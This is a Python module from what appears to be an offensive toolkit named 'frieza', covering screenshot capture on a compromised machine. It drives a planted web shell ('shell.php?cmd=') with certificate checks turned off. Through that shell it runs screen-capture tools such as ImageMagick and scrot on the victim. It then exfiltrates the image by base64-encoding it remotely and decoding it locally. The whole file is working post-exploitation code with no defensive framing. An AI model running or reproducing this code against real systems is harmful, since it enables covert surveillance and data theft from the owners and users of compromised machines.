# ============================================================================
# FILE: frieza/modules/screenshots.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Screenshots:
    """Screenshot capture module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def take_screenshot(self):
        """
        Take a screenshot of the remote system.
        
        Returns:
            str: Result message
        """
        if self.print_func:
            self.print_func("  📸 Taking screenshot...", 'yellow')
        
        # Try multiple screenshot tools
        methods = [
            ("import -window root /tmp/screenshot.png", "ImageMagick"),
            ("scrot /tmp/screenshot.png", "scrot"),
            ("gnome-screenshot -f /tmp/screenshot.png", "GNOME Screenshot")
        ]
        
        for command, tool_name in methods:
            try:
                response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=15, verify=False)
                
                # Verify screenshot was created
                verify_cmd = "ls -la /tmp/screenshot.png"
                verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
                
                if 'screenshot.png' in verify_response.text:
                    if self.print_func:
                        self.print_func(f"    ✓ Screenshot taken using {tool_name}", 'green')
                    return f"Screenshot saved to /tmp/screenshot.png (using {tool_name})"
            except:
                continue
        
        return "Failed to take screenshot - No compatible tool found"
    
    def download_screenshot(self, local_path):
        """Download the screenshot to local system."""
        try:
            command = "base64 /tmp/screenshot.png"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=30, verify=False)
            
            if response.text:
                import base64
                with open(local_path, 'wb') as f:
                    f.write(base64.b64decode(response.text))
                
                return f"Screenshot downloaded to {local_path}"
        except Exception as e:
            return f"Error: {str(e)}"